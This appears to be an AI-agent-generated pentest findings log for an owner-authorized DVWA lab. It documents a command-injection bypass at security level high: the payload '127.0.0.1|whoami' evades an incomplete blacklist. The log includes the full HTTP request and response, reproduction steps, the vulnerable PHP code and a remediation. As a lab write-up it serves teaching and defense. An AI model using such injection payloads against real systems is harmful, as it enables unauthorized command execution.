# Findings Log — DVWA Command Injection, Security: High

- Target: DVWA (XAMPP) at http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/exec/
- Scope: owner-authorized lab engagement (owner's own environment)
- Security level: high
- Date: 2026-08-18
- Methodology: scope -> recon -> enumeration -> vuln analysis -> exploitation -> evidence -> report
- Traffic routing: all HTTP via Burp proxy (host 127.0.0.1:8080, Kali [REDACTED_INTERNAL_IP]:8080)

---

## F-001 — MCP/Burp pre-flight validated for the command-injection engagement
- Phase: scope-and-authorization / recon
- Status: confirmed
- Severity: info
- Target/endpoint: Kali MCP server, Burp MCP, Burp proxy listener
- Timestamp: 2026-08-18T08:03:08Z
- Description: Pre-flight completed before touching the DVWA command-injection target. Kali API server is healthy, Burp MCP is reachable, and a canary request sent from Kali through the Burp proxy reached Burp proxy history successfully. Kali health still reports dirb/gobuster/nikto/nmap unavailable, but curl-based web testing remains available for this engagement.
- Evidence:
  - Command: mcp__kali__server_health
  - Output: status=healthy; all_essential_tools_available=false; tools_status dirb=false gobuster=false nikto=false nmap=false
  - Command: mcp__burp__get_proxy_http_history(count=1, offset=0)
  - Output: successful response from proxy history API (Burp MCP reachable)
  - Command: mcp__kali__execute_command: curl -m 12 -s -x http://[REDACTED_INTERNAL_IP]:8080 -o /dev/null -w 'diag-canary-cmdi-lowmed:%{http_code}' http://example.com/diag-canary-cmdi-lowmed
  - Output: diag-canary-cmdi-lowmed:404
  - Command: mcp__burp__get_proxy_http_history_regex(count=5, offset=0, regex=diag-canary-cmdi-lowmed)
  - Output: request GET /diag-canary-cmdi-lowmed HTTP/1.1 present in Burp history with HTTP/1.1 404 Not Found response
- Impact: establishes trustworthy logging and proxy visibility for the engagement.
- Remediation: n/a

## F-002 — Blacklist bypass leads to OS command injection in the `ip` POST parameter (security: high)
- Phase: vuln-analysis / exploitation
- Status: confirmed
- Severity: critical
- Target/endpoint: POST http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/exec/ (param `ip`)
- Timestamp: 2026-08-18T08:19:55Z
- Description: At security level HIGH the application attempts to harden the
  command-injection sink by removing a longer blacklist of characters and tokens,
  including `&`, `;`, `$`, backticks, and the exact string `| ` (pipe followed by a
  space). That defense is still incomplete on the Windows host because a bare pipe
  character without a trailing space remains valid. The exact payload
  `127.0.0.1|whoami` returned the account identity `[REDACTED_HOST\REDACTED_USER]`, proving that
  the application still executes attacker-controlled OS commands.
- Evidence:
  - HTTP Request:

    ```http
    POST /dvwa/vulnerabilities/exec/ HTTP/1.1
    Host: [REDACTED_INTERNAL_IP]
    User-Agent: curl/8.20.0
    Accept: */*
    Content-Type: application/x-www-form-urlencoded
    Cookie: PHPSESSID=[REDACTED]; security=high
    Content-Length: 35

    ip=127.0.0.1%7Cwhoami&Submit=Submit
    ```

  - HTTP Response:

    ```http
    HTTP/1.1 200 OK
    Date: Tue, 18 Aug 2026 08:19:52 GMT
    Server: Apache/2.4.58 (Win64) OpenSSL/3.1.3 PHP/8.2.12
    X-Powered-By: PHP/8.2.12
    Content-Type: text/html;charset=utf-8

    ...
    <pre>[REDACTED_HOST\REDACTED_USER]
    </pre>
    ```

  - Command (proof extraction): `mcp__kali__execute_command` with proxied curl to
    `/dvwa/vulnerabilities/exec/` using payload `127.0.0.1|whoami`
  - Output: `HTTP/1.1 200 OK` and response line `<pre>[REDACTED_HOST\REDACTED_USER]`
  - Screenshots:

    ![High command injection payload in the IP field](evidence/2026-08-18_F-002_payload_form.png)

    ![High command injection result showing whoami output](evidence/2026-08-18_F-002_result.png)
- Reproduction (step-by-step):
  1. Log in to DVWA as `admin/password`.
  2. Set the security level to `high`.
  3. Open Vulnerability: Command Injection.
  4. In the IP field enter the exact payload: `127.0.0.1|whoami`
  5. Click Submit.
  6. Observe that the page renders `[REDACTED_HOST\REDACTED_USER]` in the output block.
  7. This proves the blacklist did not neutralize all shell metacharacters and the
     web application still executed a second operating-system command.
- Vulnerable code:

  ```php
  $target = trim($_REQUEST[ 'ip' ]);
  $substitutions = array(
      '||' => '',
      '&'  => '',
      ';'  => '',
      '| ' => '',
      '-'  => '',
      '$'  => '',
      '('  => '',
      ')'  => '',
      '`'  => '',
  );
  $target = str_replace( array_keys( $substitutions ), $substitutions, $target );
  $cmd = shell_exec( 'ping  ' . $target );
  ```
- Why it is vulnerable: the code still sends user-controlled input into a shell
  command. The developer attempted to blacklist dangerous syntax, but the filter is
  pattern-based and incomplete. It removes `| ` with a following space, not every
  possible use of `|`, so `127.0.0.1|whoami` survives and is interpreted by the
  shell.
- File/path reference:
  `D:\xampp\htdocs\dvwa\vulnerabilities\exec\source\high.php` (lines 3-34)
- Impact: remote code execution remains possible even at the high level. An
  attacker can execute OS commands in the web-server context, enumerate the host,
  and continue toward broader compromise.
- Remediation: remove shell invocation for user-controlled input and replace it
  with safe logic that does not invoke the shell. Do not rely on blacklists; they
  are brittle and can usually be bypassed with alternate syntax.
